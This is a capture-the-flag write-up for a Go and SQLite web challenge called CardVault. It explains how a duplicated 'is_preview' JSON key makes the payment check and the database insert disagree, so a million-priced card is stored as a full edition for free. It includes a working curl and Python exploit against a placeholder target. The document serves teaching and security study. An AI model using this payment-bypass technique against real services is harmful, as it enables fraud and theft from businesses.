# CardVault — Writeup

**Category:** Web
**Flag:** `Securinets{...}` (local test build ships `Securinets{fake_flag_for_local_testing}`)
**TL;DR:** A **JSON parser differential** plus an **SQLite duplicate-column quirk** lets you add the million-dollar "Ace of Spades" as a *full edition* **for free**, then download its certificate (the flag) via the export endpoint.

---

## 1. The application

CardVault is a small Go HTTP service (stdlib `net/http` + SQLite). Relevant routes ([main.go](cardvault/main.go)):

```
POST /collection/add     (auth)   <-- vulnerable
GET  /collection/export  (auth)   <-- delivers the flag
```

Registering is free and each new user starts with a **bankroll of 1000** ([database.go:25](cardvault/database.go#L25)). The catalog ([catalog.go](cardvault/catalog.go)) has one prize card:

```go
{ID: "flag-of-spades", Name: "Ace of Spades", Price: 1000000, Rarity: "Ultra Rare", ...}
```

Price **1,000,000** — far beyond the bankroll, so you can never legitimately buy it.

`GET /collection/export` ([collection.go:250](cardvault/collection.go#L250)) zips the asset for every row in your collection, picking the file by the `is_preview` column:

```go
filename := "full.txt"
if item.preview {          // is_preview != 0 -> watermarked preview
    filename = "preview.txt"
}
content, _ := os.ReadFile(filepath.Join(a.assetRoot, item.listingID, filename))
```

`assets/flag-of-spades/full.txt` is the Certificate of Authenticity = the flag. So the goal:

> Get a `collection` row with `listing_id = "flag-of-spades"` **and `is_preview = 0`**, without paying 1,000,000.

---

## 2. The vulnerable endpoint: `POST /collection/add`

This handler ([collection.go:140](cardvault/collection.go#L140)) parses the **same request body twice with two different parsers**, and the two disagree about what the body means.

### Parser A — the "payment" view (struct unmarshal)

```go
var request struct {
    ListingID string `json:"listing_id"`
    IsPreview bool   `json:"is_preview"`
}
json.Unmarshal(raw, &request)
if !request.IsPreview {    // only charge for FULL editions
    // check bankroll, subtract listing.Price
}
```

Go's `encoding/json` allows **duplicate keys** and keeps the **last** one. So `...,"is_preview":false,"is_preview":true` → `request.IsPreview == true` → the code thinks it's a *preview* → **payment skipped.**

### Parser B — the "storage" view (streaming token decoder)

Before the struct parse, the handler extracts an *ordered* list of every key/value pair with a streaming `json.Decoder` ([collection.go:21](cardvault/collection.go#L21)):

```go
for dec.More() {
    keyToken, _ := dec.Token()
    var value any
    dec.Decode(&value)
    fields.columns = append(fields.columns, keyToken.(string))  // keeps EVERY key
    fields.values  = append(fields.values, value)
}
```

Unlike the struct parser, this keeps **every** occurrence of `is_preview`. `buildInsertArgs` ([collection.go:60](cardvault/collection.go#L60)) then turns each `is_preview` into an int (`false→0`, `true→1`) and appends `listing_id` + `username`, building the INSERT dynamically:

```go
query := fmt.Sprintf("INSERT INTO collection (%s) VALUES (%s)", strings.Join(columns, ","), placeholders)
// INSERT INTO collection (is_preview,is_preview,listing_id,username) VALUES (?,?,?,?)
// values: 0, 1, 'flag-of-spades', '<you>'
```

### The SQLite quirk that seals it

When a column is named more than once in an INSERT, **SQLite keeps the FIRST value and ignores the rest** (verified on 3.49.1). So the stored `is_preview` is **0** (the first value, `false`), even though the struct parser read the **last** value (`true`).

| | value used | consequence |
|---|---|---|
| **Go struct unmarshal** (payment) | **last** `is_preview` = `true` | treated as preview → **no charge** |
| **Streaming decoder → SQLite INSERT** (storage) | **first** `is_preview` = `false` → `0` | stored as **full edition** |

Result: a **full-edition** `flag-of-spades` row acquired for **free**. Exporting it reads `full.txt` → the flag.

---

## 3. Why the other guard rails don't stop it

The author anticipated tampering, but every check passes with plain ASCII duplicate keys:

- **`hasUnicodeFoldAlias`** ([collection.go:89](cardvault/collection.go#L89)) rejects Unicode case-fold look-alikes (`ſ`, Kelvin `K`, …). Our keys are plain ASCII — not rejected.
- **`validListingField`** ([collection.go:100](cardvault/collection.go#L100)) requires exactly one `listing_id` matching the struct's `ListingID`. We send one — passes.
- **catalog lookup** needs a real id; the struct sees exactly `"flag-of-spades"` — passes.
- **`asciiEqualFold`** ([collection.go:115](cardvault/collection.go#L115)) rejects any byte ≥ 0x80, blocking non-ASCII column smuggling — irrelevant to us.

Nobody guarded **duplicating a legitimate ASCII key** and letting the two parsers resolve the duplicate differently (struct = last, SQLite = first). That gap is the whole challenge.

> ⚠️ Keep the id in **plain ASCII hyphens**: `flag-of-spades`. A pasted payload with a Unicode non-breaking hyphen (U+2011) makes `catalogByID` miss → `404 unknown listing`. Only the duplicate `is_preview` key matters.

---

## 4. Exploit

Payload (`is_preview` twice — `false` then `true`):

```json
{"listing_id":"flag-of-spades","is_preview":false,"is_preview":true}
```

```bash
BASE=http://TARGET:8080

# Register (bankroll 1000)
TOKEN=$(curl -s "$BASE/register" -H 'Content-Type: application/json' \
  -d '{"username":"pwner","password":"pwner"}' | sed -E 's/.*"token":"([^"]+)".*/\1/')

# The parser-differential add (duplicate is_preview key) -- not charged
curl -s "$BASE/collection/add" -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' \
  --data-binary '{"listing_id":"flag-of-spades","is_preview":false,"is_preview":true}'

# Export and read the flag from full.txt
curl -s "$BASE/collection/export" -H "Authorization: Bearer $TOKEN" -o collection.zip
unzip -p collection.zip flag-of-spades.txt
```

Don't build the body with a `dict` — any JSON library collapses the duplicate key before it hits the wire. Send the **raw bytes**:

```python
import requests
base = "http://TARGET:8080"
tok = requests.post(f"{base}/register", json={"username":"pwner","password":"pwner"}).json()["token"]
h = {"Authorization": f"Bearer {tok}", "Content-Type": "application/json"}
requests.post(f"{base}/collection/add", headers=h,
              data=b'{"listing_id":"flag-of-spades","is_preview":false,"is_preview":true}')
open("collection.zip","wb").write(requests.get(f"{base}/collection/export", headers=h).content)
```

`GET /me` after the add shows the bankroll still at 1000 — the million-dollar card was never paid for.
